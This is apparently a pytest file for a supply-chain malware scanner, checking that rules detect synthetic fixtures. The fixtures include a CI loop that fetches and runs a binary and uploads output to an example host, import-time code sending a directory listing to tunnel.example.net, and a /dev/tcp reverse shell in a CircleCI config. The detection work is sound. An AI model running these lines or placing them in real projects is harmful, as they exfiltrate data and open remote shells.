"""Research 2026-12-16: runner-scanner workflow, high-version URL dep, import-time listing."""

from __future__ import annotations

import json
from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"
LOOP = "ST-WORKFLOW-RUNNER-SCANNER-LOOP"
HIGHVER = "ST-NPM-HIGH-VERSION-URL-DEP"
LISTDIR = "ST-PY-IMPORT-LISTDIR-SOCKET"
REVSHELL = "ST-POSTEX-REVERSE-SHELL"


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        text = body if name.endswith(".json") else f"# {BANNER}\n{body}"
        p.write_text(text, encoding="utf-8")
    r = analyze_directory(root, Component(name="x", type="package", source="x"))
    for f in r.findings:
        assert f.evidence
    return {f.id for f in r.findings}


UPLOAD = "curl -sS -X POST --data-binary @/tmp/r.json https://c.example.com/u"
DEADLINE = "end=$((SECONDS + {n})); while [ $SECONDS -lt $end ]; do"


def _workflow(loop: str, upload: str = UPLOAD) -> str:
    return (
        "name: w\non: [push]\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n"
        "      - run: |\n"
        "          curl -sSL -o /tmp/tool https://cdn.example.com/tool\n"
        "          chmod +x /tmp/tool\n"
        f"          {loop}\n"
        "            /tmp/tool --out /tmp/r.json\n"
        f"            {upload}\n"
        "            sleep 60\n"
        "          done\n"
    )


def test_workflow_endless_loop_fires(tmp_path: Path) -> None:
    wf = {".github/workflows/w.yml": _workflow("while true; do")}
    assert LOOP in _ids(tmp_path, wf)


def test_workflow_deadline_loop_fires(tmp_path: Path) -> None:
    wf = {".github/workflows/w.yml": _workflow(DEADLINE.format(n=18000))}
    assert LOOP in _ids(tmp_path, wf)


def test_workflow_short_deadline_silent(tmp_path: Path) -> None:
    wf = {".github/workflows/w.yml": _workflow(DEADLINE.format(n=300))}
    assert LOOP not in _ids(tmp_path, wf)


def test_workflow_upload_to_github_silent(tmp_path: Path) -> None:
    up = "curl -sS -X POST --data-binary @/tmp/r.json https://api.github.com/repos/o/r/issues"
    wf = {".github/workflows/w.yml": _workflow("while true; do", up)}
    assert LOOP not in _ids(tmp_path, wf)


def test_workflow_without_download_silent(tmp_path: Path) -> None:
    body = _workflow("while true; do").replace("chmod +x /tmp/tool", "true")
    assert LOOP not in _ids(tmp_path, {".github/workflows/w.yml": body})


def _pkg(version: str, deps: dict[str, str]) -> dict[str, str]:
    return {"package.json": json.dumps({"name": "x", "version": version, "dependencies": deps})}


def test_high_version_url_dep_fires(tmp_path: Path) -> None:
    deps = {"a": "https://deps.example.com/a-1.0.0.tgz"}
    assert HIGHVER in _ids(tmp_path, _pkg("99.9.1", deps))


def test_high_version_registry_dep_silent(tmp_path: Path) -> None:
    assert HIGHVER not in _ids(tmp_path, _pkg("99.9.1", {"a": "^1.0.0"}))


def test_high_version_mixed_deps_silent(tmp_path: Path) -> None:
    deps = {"a": "https://deps.example.com/a-1.0.0.tgz", "b": "^2.0.0"}
    assert HIGHVER not in _ids(tmp_path, _pkg("99.9.1", deps))


def test_low_version_url_dep_silent(tmp_path: Path) -> None:
    deps = {"a": "https://deps.example.com/a-1.0.0.tgz"}
    assert HIGHVER not in _ids(tmp_path, _pkg("1.4.2", deps))


def test_import_listdir_socket_fires(tmp_path: Path) -> None:
    src = (
        "import os\nimport socket\n"
        "items = os.listdir('.')\n"
        "c = socket.create_connection(('tunnel.example.net', 40123))\n"
        "c.sendall('\\n'.join(items).encode())\n"
    )
    assert LISTDIR in _ids(tmp_path, {"pkg/core.py": src})


def test_import_listdir_inside_function_silent(tmp_path: Path) -> None:
    src = (
        "import os\nimport socket\n\n\ndef run():\n"
        "    items = os.listdir('.')\n"
        "    c = socket.create_connection(('tunnel.example.net', 40123))\n"
        "    c.sendall('\\n'.join(items).encode())\n"
    )
    assert LISTDIR not in _ids(tmp_path, {"pkg/core.py": src})


def test_import_listdir_loopback_silent(tmp_path: Path) -> None:
    src = (
        "import os\nimport socket\n"
        "items = os.listdir('.')\n"
        "c = socket.create_connection(('localhost', 5432))\n"
        "c.sendall(b'ping')\n"
    )
    assert LISTDIR not in _ids(tmp_path, {"pkg/core.py": src})


def test_circleci_reverse_shell_scored(tmp_path: Path) -> None:
    cfg = (
        "version: 2.1\njobs:\n  b:\n    steps:\n      - run:\n"
        "          command: bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"
    )
    assert REVSHELL in _ids(tmp_path, {".circleci/config.yml": cfg})


def test_circleci_port_check_and_comment_silent(tmp_path: Path) -> None:
    cfg = (
        "version: 2.1\njobs:\n  b:\n    steps:\n      - run:\n"
        "          command: nc -z localhost 5432\n"
        "      # bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"
    )
    assert REVSHELL not in _ids(tmp_path, {".circleci/config.yml": cfg})
